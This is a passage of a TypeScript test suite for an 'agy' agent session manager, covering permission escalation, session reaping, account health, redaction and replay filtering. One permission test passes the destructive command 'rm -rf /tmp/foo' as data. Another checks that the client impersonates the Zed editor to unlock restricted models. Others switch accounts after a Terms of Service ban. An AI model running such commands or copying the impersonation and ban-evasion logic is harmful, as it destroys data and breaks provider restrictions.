      attachmentIds: ["att-audio", "att-pdf", "att-video"],
    });
    assert.equal(res.disposition, "started");

    // 等待 fake agy 处理完 session/prompt 并写出捕获文件
    const deadline = Date.now() + 5000;
    while (!fs.existsSync(capturedPath) && Date.now() < deadline) {
      await new Promise((r) => setTimeout(r, 25));
    }
    assert.ok(fs.existsSync(capturedPath), "应收到 session/prompt 请求");

    const captured = JSON.parse(fs.readFileSync(capturedPath, "utf8")) as {
      sessionId: string;
      prompt: Array<Record<string, unknown>>;
    };
    assert.equal(captured.sessionId, "sess-multimodal-1");
    assert.equal(captured.prompt.length, 4);
    assert.deepEqual(captured.prompt[0], { type: "text", text: "请总结音频、PDF 和视频内容" });
    assert.deepEqual(captured.prompt[1], {
      type: "audio",
      data: Buffer.from("OggS-audio").toString("base64"),
      mimeType: "audio/ogg",
    });
    assert.deepEqual(captured.prompt[2], {
      type: "resource_link",
      uri: pathToFileURL(path.resolve(pdfFile)).href,
      name: "doc.pdf",
      mimeType: "application/pdf",
      size: 8,
    });
    assert.deepEqual(captured.prompt[3], {
      type: "resource_link",
      uri: pathToFileURL(path.resolve(videoFile)).href,
      name: "clip.mp4",
      mimeType: "video/mp4",
      size: 9,
    });
  } finally {
    testCtx.manager.shutdown();
    await removeTempDirAsync(testCtx.dir);
    await removeTempDirAsync(dir);
  }
});

test("parseAcpAutoReview 与 localizeAgyAutoReviewTrigger 解析官方 6 种升级触发枚举并兼容双位置", () => {
  const fromParams = parseAcpAutoReview({
    _meta: {
      antigravity: {
        autoReview: {
          decision: "escalated",
          mode: "auto",
          trigger: "force_ask_hook",
        },
      },
    },
  });
  assert.deepEqual(fromParams, {
    decision: "escalated",
    mode: "auto",
    trigger: "force_ask_hook",
    reason: "PreToolUse 钩子强制要求人工确认",
  });

  const fromToolCall = parseAcpAutoReview(
    {},
    {
      _meta: {
        antigravity: {
          auto_review: {
            decision: "escalated",
            mode: "accept-edits",
            trigger: "cross_project_isolation",
          },
        },
      },
    },
  );
  assert.deepEqual(fromToolCall, {
    decision: "escalated",
    mode: "accept-edits",
    trigger: "cross_project_isolation",
    reason: "跨项目隔离拦截（访问当前工作区外路径）",
  });

  assert.equal(localizeAgyAutoReviewTrigger("effective_grant"), "命中用户 Ask 规则或显式权限策略");
  assert.equal(localizeAgyAutoReviewTrigger("default_grant"), "命中内置安全保护（敏感路径或高影响操作）");
  assert.equal(localizeAgyAutoReviewTrigger("secure_mode"), "安全模式限制，需要人工复核");
  assert.equal(localizeAgyAutoReviewTrigger("default_fallback"), "未命中自动放行条件，自动升级人工确认");
  assert.equal(localizeAgyAutoReviewTrigger("custom_policy"), "自动审查触发：custom_policy");
  assert.equal(parseAcpAutoReview({}), null);
});

test("autoReview 升级会阻止 accept-edits 自动放行，并持久化与广播升级触发原因", async () => {
  // accept-edits 模式下被 force_ask_hook 升级时，follow 策略不得自动放行
  const escalatedReview = {
    decision: "escalated",
    mode: "accept-edits",
    trigger: "force_ask_hook",
    reason: "PreToolUse 钩子强制要求人工确认",
  };
  assert.equal(
    shouldAutoApproveAgyPermission({
      permission: "follow",
      globalAutoApprove: true,
      currentModeId: "accept-edits",
      isQuestion: false,
      toolKind: "edit",
      autoReview: escalatedReview,
    }),
    false,
  );
  // 只读工具若被 autoReview 升级，风险等级至少提升为 caution
  const readRisk = classifyAgyPermissionRisk(
    { name: "read_file", title: "read_file", rawInput: { Path: "/etc/hosts" } },
    escalatedReview,
  );
  assert.equal(readRisk.riskLevel, "caution");

  // 端到端 onAgentRequest -> SQLite 持久化 + ui.request / thread.settled 广播
  const { manager, db, events, cleanup } = makeTestManager();
  try {
    const thread = db.createThread({
      projectId: null,
      title: "autoReview escalation test",
      cwd: "/tmp/keycode",
      engine: "agy",
    });
    const fakeManaged = {
      threadId: thread.id,
      channelId: "agy",
      cwd: "/tmp/keycode",
      accountId: "acc1",
      proc: { isClosed: false },
      sessionId: "sess-autoreview-1",
      modelId: "gemini-4-neon",
      currentModeId: "accept-edits",
      permission: "follow",
      configOptions: [],
      availableModes: [],
      sandboxAvailableAtStart: true,
      pendingPermissions: new Map(),
      pendingElicitations: new Map(),
      activeTurn: null,
      queue: [],
      streamFlushTimer: null,
      lastActivityAt: Date.now(),
      settledExternally: false,
    };
    (manager as unknown as { sessions: Map<string, unknown> }).sessions.set(thread.id, fakeManaged);

    const onAgentRequest = (
      manager as unknown as {
        onAgentRequest: (m: unknown, method: string, params: unknown) => Promise<unknown>;
      }
    ).onAgentRequest.bind(manager);

    const reqPromise = onAgentRequest(fakeManaged, "session/request_permission", {
      toolCall: {
        toolCallId: "call_ar_1",
        name: "edit_file",
        title: "edit_file",
        kind: "edit",
        rawInput: { Path: "/other-project/config.ts" },
      },
      options: [
        { optionId: "allow_once", name: "Allow once", kind: "allow_once" },
        { optionId: "reject_once", name: "Reject", kind: "reject_once" },
      ],
      _meta: {
        antigravity: {
          autoReview: {
            decision: "escalated",
            mode: "accept-edits",
            trigger: "cross_project_isolation",
          },
        },
      },
    });

    const saved = db.getLatestPendingRequest(thread.id);
    assert.ok(saved, "应落库待审批请求");
    assert.deepEqual(saved.autoReview, {
      decision: "escalated",
      mode: "accept-edits",
      trigger: "cross_project_isolation",
      reason: "跨项目隔离拦截（访问当前工作区外路径）",
    });

    const settledEvent = events.find((e) => e.event.type === "thread.settled");
    assert.match(
      String((settledEvent?.event.payload as { body?: string })?.body ?? ""),
      /跨项目隔离拦截/,
    );

    manager.respondUiRequest(thread.id, saved.id, { confirmed: true });
    const acpRes = await reqPromise;
    assert.deepEqual(acpRes, { outcome: { outcome: "selected", optionId: "allow_once" } });
  } finally {
    cleanup();
  }
});

test("reapIdle 加速回收含子代理历史的空闲会话，并按上限优先驱逐子代理会话且不误杀忙碌会话", () => {
  const { manager, db, cleanup } = makeTestManager();
  try {
    const internals = manager as unknown as {
      sessions: Map<string, Record<string, unknown>>;
      reapIdle(): void;
    };

    const makeIdleSession = (
      title: string,
      lastActivityAt: number,
      hasSubagentActivity: boolean,
      activeTurn: Record<string, unknown> | null = null,
    ) => {
      const thread = db.createThread({
        projectId: null,
        title,
        cwd: "/tmp/keycode",
        engine: "agy",
      });
      let killed = 0;
      const session: Record<string, unknown> = {
        threadId: thread.id,
        channelId: "agy",
        proc: {
          pid: null,
          isClosed: false,
          notify() {},
          kill() {
            killed += 1;
          },
        },
        sessionId: `s-${thread.id}`,
        cwd: "/tmp/keycode",
        accountId: null,
        modelId: null,
        lastActivityAt,
        activeTurn,
        models: [],
        configOptions: [],
        availableModes: [],
        currentModeId: null,
        permission: "follow",
        settledExternally: false,
        streamFlushTimer: null,
        hasSubagentActivity,
        queue: [],
        pendingPermissions: new Map(),
        pendingElicitations: new Map(),
      };
      internals.sessions.set(thread.id, session);
      return { threadId: thread.id, getKilled: () => killed };
    };

    const now = Date.now();
    // 1) 4 分钟前空闲：含子代理历史的应被 3 分钟 TTL 回收，普通会话保留
    const agedSubagent = makeIdleSession("子代理过期", now - 4 * 60_000, true);
    const agedNormal = makeIdleSession("普通未过期", now - 4 * 60_000, false);
    internals.reapIdle();

    assert.equal(internals.sessions.has(agedSubagent.threadId), false, "含子代理的空闲会话超 3 分钟应回收");
    assert.equal(agedSubagent.getKilled(), 1, "回收时应调用 proc.kill()");
    assert.equal(internals.sessions.has(agedNormal.threadId), true, "普通空闲会话 4 分钟内应保留");

    // 2) 空闲会话数量超过上限（默认 2）：优先驱逐含子代理历史会话，绝不驱逐运行中会话
    const recentSubagent = makeIdleSession("近期子代理", now - 5_000, true);
    const recentNormal = makeIdleSession("近期普通", now - 10_000, false);
    const busySession = makeIdleSession("忙碌会话", now - 20_000, true, {
      messageId: "m-busy",
      text: "",
      thinking: "",
      toolCalls: new Map(),
      toolStartedAt: new Map(),
      startedAt: now - 20_000,
      usage: null,
      contextUsed: 0,
      contextWindow: 1_048_576,
    });

    internals.reapIdle();

    assert.equal(internals.sessions.has(recentSubagent.threadId), false, "超上限时应优先驱逐含子代理历史的空闲会话");
    assert.equal(recentSubagent.getKilled(), 1);
    assert.equal(internals.sessions.has(agedNormal.threadId), true, "剩余普通空闲会话保留");
    assert.equal(internals.sessions.has(recentNormal.threadId), true, "最新普通空闲会话保留");
    assert.equal(internals.sessions.has(busySession.threadId), true, "忙碌会话绝不被驱逐");
    assert.equal(busySession.getKilled(), 0);

    const autoStats = manager.getAutoRecycleStats();
    assert.equal(autoStats.enabled, true);
    assert.equal(autoStats.autoRecycledSessions, 2, "自动回收计数应累计两次主动驱逐");
    assert.ok(autoStats.lastAutoRecycledAt, "应记录最近自动回收时间戳");
    assert.ok(autoStats.subagentIdleReapMs > 0);
    assert.ok(autoStats.maxIdleAgySessions >= 1);
  } finally {
    cleanup();
  }
});

test("isStandaloneDisabledReplyText 与 isQuotaBlockedError 精确识别独立封号回复而不误伤长文", () => {
  assert.equal(
    isStandaloneDisabledReplyText(
      "⚠ This service has been disabled in this account for violation of Terms of Service. Please submit an appeal to continue using this product.",
      0,
    ),
    true,
  );
  assert.equal(
    isStandaloneDisabledReplyText(
      "Eligibility check failed: Your current account is not eligible for Antigravity. Verify your account to continue.",
      0,
    ),
    true,
  );
  // 若带工具调用或长篇分析中提及该文案，绝不能误判为封号
  assert.equal(
    isStandaloneDisabledReplyText(
      "⚠ This service has been disabled in this account for violation of Terms of Service.",
      1,
    ),
    false,
  );
  assert.equal(
    isStandaloneDisabledReplyText(
      "排查了日志发现你昨晚遇到了 This service has been disabled in this account 错误，原因是……",
      0,
    ),
    false,
  );
  assert.equal(isQuotaBlockedError("账号需要验证或暂不可用（Verify your account to continue）"), true);
  assert.equal(isQuotaBlockedError("查询额度超时"), false);
});

test("startTurn 遇到独立 ToS 封号文本回复时标记 disabled，resolveDefaultAccountId 自动跳过受限号", async () => {
  const { dir, cleanup: cleanScriptDir } = makeAccountsDir();
  const fakeAgyScript = writeFakeNodeBin(
    dir,
    "fake-agy-tos",
    `import readline from "node:readline";
const rl = readline.createInterface({ input: process.stdin, crlfDelay: Infinity });
rl.on("line", (line) => {
  if (!line.trim()) return;
  const msg = JSON.parse(line);
  if (msg.method === "initialize") {
    process.stdout.write(JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: { protocolVersion: 1 } }) + "\\n");
    return;
  }
  if (msg.method === "session/new") {
    process.stdout.write(JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: { sessionId: "sess-tos-1" } }) + "\\n");
    return;
  }
  if (msg.method === "session/prompt") {
    process.stdout.write(JSON.stringify({
      jsonrpc: "2.0",
      method: "session/update",
      params: {
        sessionId: "sess-tos-1",
        update: {
          sessionUpdate: "agent_message_chunk",
          content: {
            type: "text",
            text: "⚠ This service has been disabled in this account for violation of Terms of Service.",
          },
        },
      },
    }) + "\\n");
    process.stdout.write(JSON.stringify({ jsonrpc: "2.0", id: msg.id, result: { stopReason: "end_turn" } }) + "\\n");
  }
});
`,
  );

  const testCtx = makeTestManager({ agyBin: fakeAgyScript });
  try {
    const accountsRoot = path.join(testCtx.dir, "accounts");
    writeToken(path.join(accountsRoot, "acct-alpha"), "alpha@example.com");
    writeToken(path.join(accountsRoot, "acct-beta"), "beta@example.com");

    // 未显式指定默认账号时初始选字母序第一位的 acct-alpha
    assert.equal(testCtx.manager.getDefaultAccountId(), "acct-alpha");

    const ws = path.join(testCtx.dir, "ws");
    fs.mkdirSync(ws, { recursive: true });
    const thread = testCtx.db.createThread({
      projectId: null,
      title: "tos text reply",
      cwd: ws,
      engine: "agy",
      agyAccount: "acct-alpha",
    });

    await testCtx.manager.sendMessage({
      threadId: thread.id,
      text: "hello",
      mode: "auto",
    });

    const deadline = Date.now() + 5000;
    while (testCtx.db.getThreadSummary(thread.id)?.status === "running" && Date.now() < deadline) {
      await new Promise((r) => setTimeout(r, 25));
    }

    const alpha = testCtx.manager.listAccounts().find((a) => a.id === "acct-alpha");
    assert.equal(alpha?.health.status, "disabled");
    assert.match(alpha?.health.error ?? "", /disabled in this account/i);
    // 默认账号自动避开已被标记 disabled 的 acct-alpha，回退到 acct-beta
    assert.equal(testCtx.manager.getDefaultAccountId(), "acct-beta");
  } finally {
    testCtx.manager.shutdown();
    await removeTempDirAsync(testCtx.dir);
    await removeTempDirAsync(dir);
  }
});

test("listModels 跳过受限账号、具备 singleflight 并发去重，且后台刷新跳过 403 账号", async () => {
  const { dir, cleanup: cleanScriptDir } = makeAccountsDir();
  const callsLog = path.join(dir, "models-calls.jsonl");
  const fakeAgyScript = writeFakeNodeBin(
    dir,
    "fake-agy-models",
    `import fs from "node:fs";
import path from "node:path";
const args = process.argv.slice(2);
const home = process.env.HOME || "";
fs.appendFileSync(${JSON.stringify(callsLog)}, JSON.stringify({ args, acct: path.basename(home) }) + "\\n");
if (args[0] === "models") {
  setTimeout(() => {
    process.stdout.write("gemini-4-hydrogen-high\\tGemini 4 Hydrogen (High)\\n");
    process.exit(0);
  }, 80);
}
`,
  );

  const testCtx = makeTestManager({ agyBin: fakeAgyScript });
  try {
    const accountsRoot = path.join(testCtx.dir, "accounts");
    writeToken(path.join(accountsRoot, "acct-banned"), "a-banned@example.com");
    writeToken(path.join(accountsRoot, "acct-good"), "z-good@example.com");

    const internals = testCtx.manager as unknown as {
      health: AgyAccountHealthStore;
      quota: {
        queryAccount: (acc: unknown, force?: boolean) => Promise<unknown>;
      };
      runAutoQuotaRefresh: () => Promise<void>;
    };
    internals.health.mark("acct-banned", "disabled", "PERMISSION_DENIED (code 403)");

    // 并发两次强制刷新：singleflight 仅触发 1 次子进程，且跳过 acct-banned 选择 acct-good
    const [m1, m2] = await Promise.all([
      testCtx.manager.listModels(true),
      testCtx.manager.listModels(true),
    ]);
    assert.equal(m1.length, 1);
    assert.equal(m1[0]?.modelId, "gemini-4-hydrogen");
    assert.equal(m2[0]?.modelId, "gemini-4-hydrogen");

    const calls = fs
      .readFileSync(callsLog, "utf8")
      .trim()
      .split("\n")
      .map((line) => JSON.parse(line) as { args: string[]; acct: string });
    assert.equal(calls.length, 1, "并发调用 listModels 应去重为单次执行");
    assert.equal(calls[0]?.acct, "acct-good", "应跳过 disabled 的 acct-banned");

    // 把 acct-good 也标成 disabled 后再调用 listModels(true)，不再触发 CLI 调用，安全返回缓存
    internals.health.mark("acct-good", "disabled", "Verify your account to continue");
    const cachedFallback = await testCtx.manager.listModels(true);
    assert.equal(cachedFallback.length, 1);
    const callsAfter = fs.readFileSync(callsLog, "utf8").trim().split("\n");
    assert.equal(callsAfter.length, 1, "全部账号受限时不得继续调用 agy models");

    // 后台 runAutoQuotaRefresh 同样跳过所有受限账号
    await internals.runAutoQuotaRefresh();
    const callsAfterQuota = fs.readFileSync(callsLog, "utf8").trim().split("\n");
    assert.equal(callsAfterQuota.length, 1, "后台自动刷新应跳过受限账号");
  } finally {
    testCtx.cleanup();
    cleanScriptDir();
  }
});

test("buildAgyClientInfo 在 agy 1.5.1 之前伪装 Zed，其余如实上报 Apsis", () => {
  // 1.5.1 起 agy 对所有客户端开放非 Gemini 模型，无需再伪装
  assert.deepEqual(buildAgyClientInfo("1.5.29"), { name: "apsis", title: "Apsis", version: "0.10.0" });
  assert.equal(buildAgyClientInfo("1.5.1").name, "apsis");
  // 早于 1.5.1 只放行 Zed 之类白名单客户端
  assert.deepEqual(buildAgyClientInfo("1.4.9"), { name: "zed", version: "0.0.0" });
  assert.deepEqual(buildAgyClientInfo("1.5.0"), { name: "zed", version: "0.0.0" });
  // 版本探测失败时保守伪装 Zed，防止老版本自定义二进制把模型锁死为仅 Gemini
  assert.equal(buildAgyClientInfo(null).name, "zed");
});

test("AgyAcpProcess 保留脱敏 stderr 尾部摘录，并在 onRequest 抛错时回标准 JSON-RPC error", async () => {
  const excerpt = sanitizeAcpStderrExcerpt(
    "fatal: Bearer secret_token_12345678 https://auth.example?access_token=abc&code=xyz AIzaSyD12345678901234567890",
  );
  assert.doesNotMatch(excerpt, /secret_token_12345678|access_token=abc|code=xyz|AIzaSyD/);
  assert.match(excerpt, /\[REDACTED\]/);

  const { dir, cleanup } = makeAccountsDir();
  const capturedPath = path.join(dir, "rpc-error-response.json");
  const script = writeFakeNodeBin(
    dir,
    "fake-rpc-err",
    `import fs from "node:fs";
import readline from "node:readline";

process.stderr.write("boot failed: Bearer super_secret_token_value_999\\n");
// 主动发两条 Agent -> Client 请求，分别测试自定义错误码和默认 -32603
process.stdout.write(JSON.stringify({ jsonrpc: "2.0", id: "req-1", method: "custom/bad_params", params: {} }) + "\\n");
process.stdout.write(JSON.stringify({ jsonrpc: "2.0", id: "req-2", method: "custom/boom", params: {} }) + "\\n");

const received = [];
const rl = readline.createInterface({ input: process.stdin, crlfDelay: Infinity });
rl.on("line", (line) => {
  if (!line.trim()) return;
  received.push(JSON.parse(line));
  if (received.length === 2) {
    fs.writeFileSync(${JSON.stringify(capturedPath)}, JSON.stringify(received));
    process.exit(2);
  }
});
`,
  );

  try {
    const exitReason = await new Promise<string>((resolve) => {
      new AgyAcpProcess({
        bin: script,
        cwd: dir,
        onRequest: async (method) => {
          if (method === "custom/bad_params") {
            throw new AcpJsonRpcError(-32602, "invalid path");
          }
          throw new Error("unexpected handler crash");
        },
        onExit: (reason) => resolve(reason),
      });
    });

    assert.match(exitReason, /code=2/);
    assert.match(exitReason, /boot failed: Bearer \[REDACTED\]/);
    assert.doesNotMatch(exitReason, /super_secret_token_value_999/);

    const responses = JSON.parse(fs.readFileSync(capturedPath, "utf8")) as Array<{
      id: string;
      result?: unknown;
      error?: { code: number; message: string };
    }>;
    assert.equal(responses.length, 2);
    assert.equal(responses[0]?.id, "req-1");
    assert.equal(responses[0]?.result, undefined);
    assert.deepEqual(responses[0]?.error, { code: -32602, message: "invalid path" });
    assert.equal(responses[1]?.id, "req-2");
    assert.equal(responses[1]?.result, undefined);
    assert.deepEqual(responses[1]?.error, { code: -32603, message: "unexpected handler crash" });
  } finally {
    cleanup();
  }
});

test("abortThread 后紧接着 sendMessage 会等待旧 session/prompt 收口后再发新一轮", async () => {
  const { manager, db, cleanup } = makeTestManager();
  const thread = db.createThread({
    projectId: null,
    title: "cancel wait gate",
    cwd: "/tmp/keycode",
    engine: "agy",
  });

  const order: string[] = [];
  let resolveFirst!: (value: unknown) => void;
  let resolveSecond!: (value: unknown) => void;
  let callIndex = 0;

  const fakeProc = {
    isClosed: false,
    notify(method: string) {
      order.push(`notify:${method}`);
    },
    kill() {},
    request(method: string) {
      callIndex += 1;
      order.push(`request:${method}#${callIndex}`);
      if (callIndex === 1) {
        return new Promise((resolve) => {
          resolveFirst = resolve;
        });
      }
      return new Promise((resolve) => {
        resolveSecond = resolve;
      });
    },
  };

  const internals = manager as unknown as {
    sessions: Map<string, Record<string, unknown>>;
    startTurn(session: Record<string, unknown>, input: { text: string; images: [] }): void;
  };

  try {
    const session: Record<string, unknown> = {
      threadId: thread.id,
      channelId: "agy",
      proc: fakeProc,
      sessionId: "s-cancel-gate",
      cwd: "/tmp/keycode",
      accountId: null,
      homePath: null,
      modelId: null,
      lastActivityAt: Date.now(),
      activeTurn: null,
      inFlightPrompt: null,
      cancelWaitPromise: null,
      models: [],
      promptCapabilities: DEFAULT_ACP_PROMPT_CAPABILITIES,
      configOptions: [],
      availableModes: [],
      currentModeId: null,
      sandboxAvailableAtStart: isAgySandboxAvailable(),
      permission: "follow",
      settledExternally: false,
      streamFlushTimer: null,
      queue: [],
      pendingPermissions: new Map(),
      pendingElicitations: new Map(),
    };
    internals.sessions.set(thread.id, session);

    internals.startTurn(session, { text: "第一轮", images: [] });
    await manager.abortThread(thread.id);
    assert.equal(db.getThreadSummary(thread.id)?.status, "interrupted");

    // 紧接着发起第二轮：在第一轮返回前不应发出第二个 session/prompt
    const sendPromise = manager.sendMessage({ threadId: thread.id, text: "第二轮", mode: "auto" });
    await new Promise((r) => setTimeout(r, 40));
    assert.equal(callIndex, 1, "上一轮被 cancel 的 prompt 尚未收口，不应提前发出第二轮");

    // 第一轮收口后，第二轮立刻发出
    order.push("first-settled");
    resolveFirst({ stopReason: "cancelled" });
    const res = await sendPromise;
    assert.equal(res.disposition, "started");
    assert.equal(callIndex, 2);
    assert.deepEqual(order, [
      "request:session/prompt#1",
      "notify:session/cancel",
      "first-settled",
      "request:session/prompt#2",
    ]);

    resolveSecond({ stopReason: "end_turn" });
    await Promise.resolve();
    await Promise.resolve();
    assert.equal(db.getThreadSummary(thread.id)?.status, "idle");
  } finally {
    cleanup();
  }
});

test("session/prompt 返回 stopReason=refusal 时判定为配额失败而非假完成", async () => {
  const { manager, db, cleanup } = makeTestManager();
  const thread = db.createThread({
    projectId: null,
    title: "refusal outcome",
    cwd: "/tmp/keycode",
    engine: "agy",
  });

  const fakeProc = {
    isClosed: false,
    notify() {},
    kill() {},
    request() {
      return Promise.resolve({ stopReason: "refusal" });
    },
  };

  const internals = manager as unknown as {
    sessions: Map<string, Record<string, unknown>>;
    startTurn(session: Record<string, unknown>, input: { text: string; images: [] }): void;
  };

  try {
    const session: Record<string, unknown> = {
      threadId: thread.id,
      channelId: "agy",
      proc: fakeProc,
      sessionId: "s-refusal",
      cwd: "/tmp/keycode",
      accountId: null,
      homePath: null,
      modelId: null,
      lastActivityAt: Date.now(),
      activeTurn: null,
      inFlightPrompt: null,
      cancelWaitPromise: null,
      models: [],
      promptCapabilities: DEFAULT_ACP_PROMPT_CAPABILITIES,
      configOptions: [],
      availableModes: [],
      currentModeId: null,
      sandboxAvailableAtStart: isAgySandboxAvailable(),
      permission: "follow",
      settledExternally: false,
      streamFlushTimer: null,
      queue: [],
      pendingPermissions: new Map(),
      pendingElicitations: new Map(),
    };
    internals.sessions.set(thread.id, session);

    internals.startTurn(session, { text: "触发配额限制", images: [] });
    await new Promise((r) => setTimeout(r, 20));

    const summary = db.getThreadSummary(thread.id);
    assert.equal(summary?.status, "error");
    assert.match(summary?.lastError ?? "", /配额已用尽/);
    assert.match(summary?.lastError ?? "", /QUOTA_EXHAUSTED/);
  } finally {
    cleanup();
  }
});

test("AgySessionManager 在 pending 态定位真实行号 Diff 并清洗大载荷，且透传 agy.security.warning", async () => {
  const { manager, db, dir, cleanup } = makeTestManager();
  const targetFile = path.join(dir, "sample.ts");
  fs.writeFileSync(targetFile, "const a = 1;\nconst b = 2;\nconst c = 3;\n", "utf8");

  const thread = db.createThread({
    projectId: null,
    title: "diff & payload",
    cwd: dir,
    engine: "agy",
  });

  const fakeProc = {
    isClosed: false,
    notify() {},
    kill() {},
    request() {
      return new Promise(() => {});
    },
  };

  const internals = manager as unknown as {
    sessions: Map<string, Record<string, unknown>>;
    startTurn(session: Record<string, unknown>, input: { text: string; images: [] }): void;
    onNotification(session: Record<string, unknown>, method: string, params: unknown): void;
    onAgentRequest(session: Record<string, unknown>, method: string, params: unknown): Promise<unknown>;
  };

  try {
    const session: Record<string, unknown> = {
      threadId: thread.id,
      channelId: "agy",
      proc: fakeProc,
      sessionId: "s-diff-clean",
      cwd: dir,
      accountId: null,
      homePath: null,
      modelId: null,
      lastActivityAt: Date.now(),
      activeTurn: null,
      inFlightPrompt: null,
      cancelWaitPromise: null,
      models: [],
      promptCapabilities: DEFAULT_ACP_PROMPT_CAPABILITIES,
      configOptions: [],
      availableModes: [],
      currentModeId: null,
      sandboxAvailableAtStart: isAgySandboxAvailable(),
      permission: "ask",
      settledExternally: false,
      streamFlushTimer: null,
      queue: [],
      pendingPermissions: new Map(),
      pendingElicitations: new Map(),
    };
    internals.sessions.set(thread.id, session);
    internals.startTurn(session, { text: "修改 sample.ts", images: [] });

    // 1. pending 态趁文件未改前到达，同时混入 data:image/ 脏字段
    internals.onNotification(session, "session/update", {
      update: {
        sessionUpdate: "tool_call",
        toolCallId: "edit-1",
        name: "replace_file_content",
        kind: "edit",
        status: "pending",
        rawInput: {
          TargetFile: targetFile,
          TargetContent: "const b = 2;",
          ReplacementContent: "const b = 20;",
          StartLine: 1,
          EndLine: 3,
          screenshot: "data:image/png;base64,HUGEBASE64",
        },
        content: [{ type: "diff", path: targetFile, oldText: "const b = 2;", newText: "const b = 20;" }],
      },
    });

    // 模拟文件已落盘修改，且 completed 帧不再携带 rawInput
    fs.writeFileSync(targetFile, "const a = 1;\nconst b = 20;\nconst c = 3;\n", "utf8");
    internals.onNotification(session, "session/update", {
      update: {
        sessionUpdate: "tool_call_update",
        toolCallId: "edit-1",
        status: "completed",
        content: [{ type: "diff", path: targetFile, oldText: "const b = 2;", newText: "const b = 20;" }],
      },
    });

    const activeTurn = session.activeTurn as { toolCalls: Map<string, { argsJson: string; resultText: string | null }> };
    const record = activeTurn.toolCalls.get("edit-1");
    assert.ok(record);
    assert.doesNotMatch(record.argsJson, /HUGEBASE64/, "data:image 应已被清洗掉");
    assert.match(record.resultText ?? "", /@@ -2 \+2 @@/, "completed 帧仍应保留 pending 态定位的真实行号 diff");
    assert.match(record.resultText ?? "", /-const b = 2;/);
    assert.match(record.resultText ?? "", /\+const b = 20;/);

    // 2. 审批请求上的 agy.security.warning 应透传进待确认卡片 message
    void internals.onAgentRequest(session, "session/request_permission", {
      toolCall: {
        toolCallId: "cmd-1",
        title: "Run command",
        kind: "execute",
        rawInput: { CommandLine: "rm -rf /tmp/foo" },
      },
      options: [
        { optionId: "once", name: "Allow once", kind: "allow_once" },
        {
          optionId: "always",
          name: "Allow always",
          kind: "allow_always",
          _meta: {
            "agy.security.warning": {
              message: "Allows arbitrary shell commands without further prompts",
            },
          },
        },
      ],
    });
    const pending = db.getLatestPendingRequest(thread.id);
    assert.ok(pending);
    assert.match(pending.message ?? "", /\[安全提示\] Allows arbitrary shell commands without further prompts/);
  } finally {
    cleanup();
  }
});

test("onNotification 过滤 isReplay / 串台 sessionId / 握手前重放噪音，且 additionalDirectories 不包含 uploadsDir", () => {
  const { manager, db, dir, cleanup } = makeTestManager();
  try {
    const wsDir = path.join(dir, "workspace");
    fs.mkdirSync(wsDir, { recursive: true });
    fs.mkdirSync(path.join(dir, "uploads"), { recursive: true });
    const thread = db.createThread({
      projectId: null,
      title: "新会话",
      cwd: wsDir,
      engine: "agy",
    });

    const internals = manager as unknown as {
      sessions: Map<string, Record<string, unknown>>;
      onNotification(session: Record<string, unknown>, method: string, params: unknown): void;
      resolveAdditionalDirectories(summary: { projectId: string | null }, cwd: string): string[];
    };

    // 1. 对齐上游 #37997：additionalDirectories 不应纳入 uploadsDir，避免扰乱工作区 cwd 边界判定
    const extraDirs = internals.resolveAdditionalDirectories({ projectId: null }, wsDir);
    assert.equal(
      extraDirs.some((d) => d.endsWith(`${path.sep}uploads`) || d === path.resolve(dir, "uploads")),
      false,
      `additionalDirectories 不应包含 uploadsDir，实际: ${JSON.stringify(extraDirs)}`,
    );

    const session: Record<string, unknown> = {
      threadId: thread.id,
      channelId: "agy",
      proc: { isClosed: false, notify() {}, kill() {} },
      sessionId: null,
      cwd: wsDir,
      accountId: null,
      homePath: null,
      modelId: null,
      lastActivityAt: Date.now(),
      activeTurn: null,
      models: [],
      promptCapabilities: DEFAULT_ACP_PROMPT_CAPABILITIES,
      configOptions: [],
      availableModes: [],
      currentModeId: null,
      sandboxAvailableAtStart: isAgySandboxAvailable(),
      permission: "follow",
      settledExternally: false,
      streamFlushTimer: null,
      queue: [],
      pendingPermissions: new Map(),
      pendingElicitations: new Map(),
    };
    internals.sessions.set(thread.id, session);

    // 2. 握手完成前（sessionId === null）的 session_info_update 应被忽略，但 current_mode_update 放行
    internals.onNotification(session, "session/update", {
      sessionId: "s-loaded",
      update: { sessionUpdate: "session_info_update", title: "历史旧标题" },
    });
    assert.equal(db.getThreadSummary(thread.id)?.title, "新会话");

    internals.onNotification(session, "session/update", {
      sessionId: "s-loaded",
      update: { sessionUpdate: "current_mode_update", currentModeId: "plan" },
    });
    assert.equal(session.currentModeId, "plan");

    // 3. 握手完成后，带 _meta.isReplay 或不同 sessionId 的更新都必须丢弃
    session.sessionId = "s-live";
    internals.onNotification(session, "session/update", {
      sessionId: "s-live",
      _meta: { isReplay: true },
      update: { sessionUpdate: "session_info_update", title: "重放标题" },
    });
    assert.equal(db.getThreadSummary(thread.id)?.title, "新会话");

    internals.onNotification(session, "session/update", {
      sessionId: "s-other",
      update: { sessionUpdate: "session_info_update", title: "别的会话标题" },
    });
    assert.equal(db.getThreadSummary(thread.id)?.title, "新会话");

    // 4. 正常匹配当前 sessionId 且非 replay 的更新生效
    internals.onNotification(session, "session/update", {
      sessionId: "s-live",
      update: { sessionUpdate: "session_info_update", title: "真实实时标题" },
    });
    assert.equal(db.getThreadSummary(thread.id)?.title, "真实实时标题");
  } finally {
    cleanup();
  }
});

test("AgySessionManager 默认优先使用已安装的托管版 agy_acp_server.par，自动 authenticate 并禁用 run_workflow", async () => {
  const testCtx = makeTestManager();
  try {
    const capturedPath = path.join(testCtx.dir, "managed-e2e.json");
    const runtimeDir = path.join(testCtx.dir, "antigravity", "runtime", "1.4.5");
    fs.mkdirSync(runtimeDir, { recursive: true });
    const fakePar = path.join(
      runtimeDir,
      process.platform === "win32" ? "agy_acp_server.cmd" : "agy_acp_server.par",
    );
    const fakeParScript = path.join(runtimeDir, "fake-managed.mjs");
    const fakeHarness = path.join(
      runtimeDir,
      process.platform === "win32" ? "localharness_external.exe" : "localharness_external",
    );
    fs.writeFileSync(fakeHarness, "#!/bin/sh\nexit 0\n", { mode: 0o755 });
    writeFakeNodeWrapper(fakePar, fakeParScript);
    if (process.platform === "win32") {
      fs.writeFileSync(
        path.join(testCtx.dir, "antigravity", "runtime", "active.json"),
        JSON.stringify({ version: "1.4.5", executableName: "agy_acp_server.cmd" }),
      );
    }
    fs.writeFileSync(
      fakeParScript,
      `import fs from "node:fs";
import readline from "node:readline";

